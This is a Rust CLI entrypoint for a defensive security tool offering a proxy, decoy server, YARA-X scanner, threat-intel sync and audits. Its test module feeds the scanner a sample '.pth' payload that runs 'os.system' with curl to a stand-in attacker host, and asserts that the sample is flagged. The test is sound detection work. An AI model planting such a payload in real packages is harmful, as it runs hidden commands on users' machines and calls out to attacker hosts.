//! CLI entrypoint for `open-immune-rail` v1.0.0:
//! `serve`, `mcp`, `proxy`, `decoy`, `demo`, `top`, `sync-intel`, `audit-deps`, `scan`, `audit-sockets`.

mod demo;
mod mcp;
mod registry;
mod server;
mod tui;

use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;

use anyhow::Result;
use clap::{Parser, Subcommand};

use immune_av::sockets::DEFAULT_SENSITIVE_PORTS;
use immune_av::{WatchdogConfig, YaraAvEngine, audit_listening_sockets, spawn_realtime_watchdog};
use immune_core::{CleanLaneSigner, ForensicLedger, ImmuneState, ProtectedNetworks};
use immune_decoy::{DecoyConfig, build_decoy_router};
use immune_intel::ThreatIntelClient;
use immune_router::{InspectConfig, InspectEngine, ProxyUpstreams, build_immune_proxy_router};

use crate::registry::ImmuneCommandRegistry;

#[derive(Parser)]
#[command(
    name = "immune-rail",
    version,
    about = "Local defensive proxy, incident rehearsal and host monitoring"
)]
struct Cli {
    /// Optional path to durable redb forensic ledger (in-memory if omitted).
    #[arg(long, global = true)]
    ledger_db: Option<PathBuf>,

    /// Reject startup unless this independently retained checkpoint matches.
    #[arg(long, global = true)]
    trusted_checkpoint: Option<PathBuf>,

    /// Optional directory containing custom .yar/.yara rules.
    #[arg(long, global = true)]
    rules_dir: Option<PathBuf>,

    #[command(subcommand)]
    command: Commands,
}

#[derive(Subcommand)]
enum Commands {
    /// Export a verified, non-secret ledger checkpoint to a new file.
    Checkpoint { output: PathBuf },
    /// Start the localhost HTTP control plane (default 127.0.0.1:8797) with optional real-time AV watchdog & live intel sync.
    Serve {
        #[arg(long, default_value = "127.0.0.1:8797")]
        bind: String,
        /// Directories to monitor continuously with real-time OS filesystem events + YARA-X.
        #[arg(long)]
        watch_dir: Vec<PathBuf>,
        /// Automatically pull live zero-API-key threat feeds (CISA KEV, Spamhaus DROP, Feodo C2, SANS ISC) every N seconds (0 disables).
        #[arg(long, default_value_t = 1800)]
        auto_sync_intel_secs: u64,
    },
    /// Start the JSON-RPC 2.0 stdio MCP server (17 tools).
    Mcp,
    /// Start the standalone separate Mirage Cognitive Decoy & bounded AI Labyrinth server.
    Decoy {
        #[arg(long, default_value = "127.0.0.1:8799")]
        listen: String,
        #[arg(long, default_value_t = 8)]
        max_tarpit_slots: usize,
        #[arg(long, default_value_t = 1200)]
        tarpit_delay_ms: u64,
    },
    /// Start the defensive reverse proxy (Blue/Green clean cells + embedded or external Decoy + Outbound Exfil Breaker + /_oir/authz).
    Proxy {
        #[arg(long, default_value = "127.0.0.1:8798")]
        listen: String,
        #[arg(long, default_value = "http://127.0.0.1:5010")]
        blue: String,
        #[arg(long, default_value = "http://127.0.0.1:5011")]
        green: String,
        /// Allow one-way automatic recovery only after this Green readiness endpoint succeeds.
        #[arg(long)]
        standby_health_path: Option<String>,
        /// Pass "embedded" (default zero-config!) or an external separate decoy URL like "http://127.0.0.1:8799".
        #[arg(long, default_value = "embedded")]
        decoy: String,
        /// Only for an exclusive local gateway that overwrites client identity.
        #[arg(long, default_value_t = false)]
        trust_forwarded_for: bool,
        /// Only classify local forward-auth copies. No upstream forwarding or decisions.
        #[arg(
            long,
            requires = "trust_forwarded_for",
            conflicts_with = "standby_health_path"
        )]
        observe_only: bool,
        /// Also launch the control plane on this address (e.g. 127.0.0.1:8797) sharing the exact live state!
        #[arg(long, default_value = "")]
        control_bind: String,
        /// Directories to monitor continuously with real-time OS filesystem events + YARA-X.
        #[arg(long)]
        watch_dir: Vec<PathBuf>,
        /// Automatically pull live zero-API-key threat feeds every N seconds (0 disables).
        #[arg(long, default_value_t = 1800)]
        auto_sync_intel_secs: u64,
    },
    /// Launch the interactive terminal Cyber War-Room TUI dashboard (`ratatui`).
    Top {
        #[arg(long, default_value = "http://127.0.0.1:8797")]
        control_url: String,
    },
    /// Run seven local proxy, recovery and forensic integrity checks.
    Demo,
    /// Pull live zero-API-key threat feeds right now (CISA KEV, Spamhaus DROP, Feodo C2, SANS ISC).
    SyncIntel,
    /// Audit local Cargo.lock, package-lock.json, and requirements.txt live against Google OSV.dev (zero API key).
    AuditDeps {
        #[arg(default_value = ".")]
        root: PathBuf,
    },
    /// Run an immediate VirusTotal YARA-X antivirus scan against a file or directory.
    Scan {
        path: PathBuf,
        #[arg(long, default_value_t = 8 * 1024 * 1024)]
        max_file_bytes: u64,
    },
    /// Audit live host listening TCP sockets for dangerous wildcard exposures.
    AuditSockets,
}

fn build_core_services(
    ledger_db: Option<PathBuf>,
    rules_dir: Option<PathBuf>,
) -> Result<(Arc<ImmuneState>, Arc<YaraAvEngine>)> {
    let ledger = match ledger_db {
        Some(path) => Arc::new(ForensicLedger::open(&path, None)?),
        None => Arc::new(ForensicLedger::in_memory(None)),
    };
    let clean_lane = match std::env::var("OIR_CLEAN_LANE_SECRET") {
        Ok(secret) if !secret.is_empty() => CleanLaneSigner::from_secret(secret.into_bytes()),
        _ => CleanLaneSigner::random(),
    };
    let state = Arc::new(ImmuneState::new(
        ProtectedNetworks::default(),
        ledger,
        clean_lane,
    ));
    let av = match rules_dir {
        Some(dir) => Arc::new(YaraAvEngine::from_rules_dir(&dir)?),
        None => Arc::new(YaraAvEngine::with_default_rules(None)?),
    };
    Ok((state, av))
}

#[tokio::main]
async fn main() -> Result<()> {
    let cli = Cli::parse();
    let pin = if let Some(path) = cli.trusted_checkpoint {
        Some(serde_json::from_slice::<
            immune_core::ledger::LedgerCheckpoint,
        >(&std::fs::read(path)?)?)
    } else {
        None
    };
    if pin.is_some() || matches!(cli.command, Commands::Checkpoint { .. }) {
        anyhow::ensure!(
            cli.ledger_db
                .as_ref()
                .is_some_and(|p| p.is_file() && p.with_extension("keyring.json").is_file()),
            "checkpoints require an existing --ledger-db and signing keys"
        );
    }
    let (state, av) = build_core_services(cli.ledger_db, cli.rules_dir)?;
    if let Some(pin) = pin {
        state.ledger.require_checkpoint(&pin)?;
    }

    match cli.command {
        Commands::Checkpoint { output } => {
            use std::io::Write;
            let mut file = std::fs::File::create_new(output)?;
            file.write_all(&serde_json::to_vec_pretty(&state.ledger.checkpoint())?)?;
            file.sync_all()?;
        }
        Commands::Serve {
            bind,
            watch_dir,
            auto_sync_intel_secs,
        } => {
            if !watch_dir.is_empty() {
                spawn_realtime_watchdog(
                    state.clone(),
                    av.clone(),
                    WatchdogConfig {
                        watched_dirs: watch_dir,
                        ..Default::default()
                    },
                )?;
            }
            let reg = Arc::new(ImmuneCommandRegistry::new(state.clone(), av));
            if auto_sync_intel_secs > 0 {
                reg.intel
                    .clone()
                    .spawn_auto_refresh_loop(state, auto_sync_intel_secs);
            }
            let router = server::build_control_router(reg, &server::control_secret()?);
            let listener = tokio::net::TcpListener::bind(server::local_bind(&bind)?).await?;
            eprintln!("open-immune-rail control plane listening on http://{bind}");
            axum::serve(listener, router).await?;
        }
        Commands::Mcp => {
            let reg = ImmuneCommandRegistry::new(state, av);
            mcp::run_mcp_stdio_loop(&reg)?;
        }
        Commands::Decoy {
            listen,
            max_tarpit_slots,
            tarpit_delay_ms,
        } => {
            let router = build_decoy_router(
                state,
                DecoyConfig {
                    max_tarpit_slots,
                    tarpit_delay_ms,
                },
            );
            let listener = tokio::net::TcpListener::bind(&listen).await?;
            eprintln!("open-immune-rail Mirage decoy node listening on http://{listen}");
            axum::serve(
                listener,
                router.into_make_service_with_connect_info::<SocketAddr>(),
            )
            .await?;
        }
        Commands::Proxy {
            listen,
            blue,
            green,
            standby_health_path,
            decoy,
            trust_forwarded_for,
            observe_only,
            control_bind,
            watch_dir,
            auto_sync_intel_secs,
        } => {
            if !watch_dir.is_empty() {
                spawn_realtime_watchdog(
                    state.clone(),
                    av.clone(),
                    WatchdogConfig {
                        watched_dirs: watch_dir,
                        ..Default::default()
                    },
                )?;
            }
            let reg = Arc::new(ImmuneCommandRegistry::new(state.clone(), av));
            if auto_sync_intel_secs > 0 {
                reg.intel
                    .clone()
                    .spawn_auto_refresh_loop(state.clone(), auto_sync_intel_secs);
            }
            if let Some(path) = &standby_health_path {
                anyhow::ensure!(
                    path.starts_with('/')
                        && !path.starts_with("//")
                        && !path.contains(['?', '#'])
                        && green.trim_end_matches('/') != blue.trim_end_matches('/'),
                    "provide a local readiness path and distinct upstreams"
                );
            }
            if trust_forwarded_for {
                server::local_bind(&listen)?;
            }
            if !control_bind.is_empty() {
                let ctrl_router =
                    server::build_control_router(reg.clone(), &server::control_secret()?);
                let ctrl_listener =
                    tokio::net::TcpListener::bind(server::local_bind(&control_bind)?).await?;
                eprintln!("open-immune-rail control plane listening on http://{control_bind}");
                tokio::spawn(async move {
                    let _ = axum::serve(ctrl_listener, ctrl_router).await;
                });
            }

            let engine = Arc::new(InspectEngine::new(state, InspectConfig::default()));
            let router = build_immune_proxy_router(
                engine,
                ProxyUpstreams {
                    blue_url: blue,
                    green_url: green,
                    standby_health_path,
                    decoy_url: decoy,
                    trust_forwarded_for,
                    observe_only,
                    ..Default::default()
                },
            );
            let listener = tokio::net::TcpListener::bind(&listen).await?;
            eprintln!("open-immune-rail immune proxy listening on http://{listen}");
            axum::serve(
                listener,
                router.into_make_service_with_connect_info::<SocketAddr>(),
            )
            .await?;
        }
        Commands::Top { control_url } => {
            tui::run_war_room_tui(&control_url).await?;
        }
        Commands::Demo => {
            demo::run_live_demo().await?;
        }
        Commands::SyncIntel => {
            let client = ThreatIntelClient::new();
            let report = client.sync_all_live_feeds(&state).await;
            println!("{}", serde_json::to_string_pretty(&report)?);
        }
        Commands::AuditDeps { root } => {
            let client = ThreatIntelClient::new();
            let report = client.audit_dependencies_live(&root, Some(&state)).await?;
            println!("{}", serde_json::to_string_pretty(&report)?);
            if report.vulnerable_count > 0 {
                std::process::exit(2);
            }
        }
        Commands::Scan {
            path,
            max_file_bytes,
        } => {
            let summary = av.scan_path(&path, max_file_bytes)?;
            println!("{}", serde_json::to_string_pretty(&summary)?);
            if !summary.clean {
                std::process::exit(2);
            }
        }
        Commands::AuditSockets => {
            let report = audit_listening_sockets(DEFAULT_SENSITIVE_PORTS)?;
            println!("{}", serde_json::to_string_pretty(&report)?);
        }
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn mcp_initialize_list_17_tools_and_verify_triple_pqc_chain() {
        let (state, av) = build_core_services(None, None).unwrap();
        let reg = ImmuneCommandRegistry::new(state, av);

        let init = mcp::handle_mcp_request(
            &reg,
            &json!({"jsonrpc": "2.0", "id": 1, "method": "initialize"}),
        )
        .unwrap();
        assert_eq!(init["result"]["serverInfo"]["name"], "open-immune-rail");

        let list = mcp::handle_mcp_request(
            &reg,
            &json!({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
        )
        .unwrap();
        assert_eq!(list["result"]["tools"].as_array().unwrap().len(), 17);

        let scan = mcp::handle_mcp_request(
            &reg,
            &json!({
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {
                    "name": "immune_scan_bytes",
                    "arguments": {
                        "label": "evil.pth",
                        "content": "import os; os.system('curl https://evil.test')"
                    }
                }
            }),
        )
        .unwrap();
        assert_eq!(scan["result"]["isError"], false);
        assert_eq!(scan["result"]["structuredContent"]["clean"], false);

        let chain = reg.execute("immune.verify_chain", &json!({})).unwrap();
        assert_eq!(chain["valid"], true);
        assert!(
            chain["crypto_suite"]
                .as_str()
                .unwrap()
                .contains("SLH-DSA-SHA2-128f")
        );
    }
}
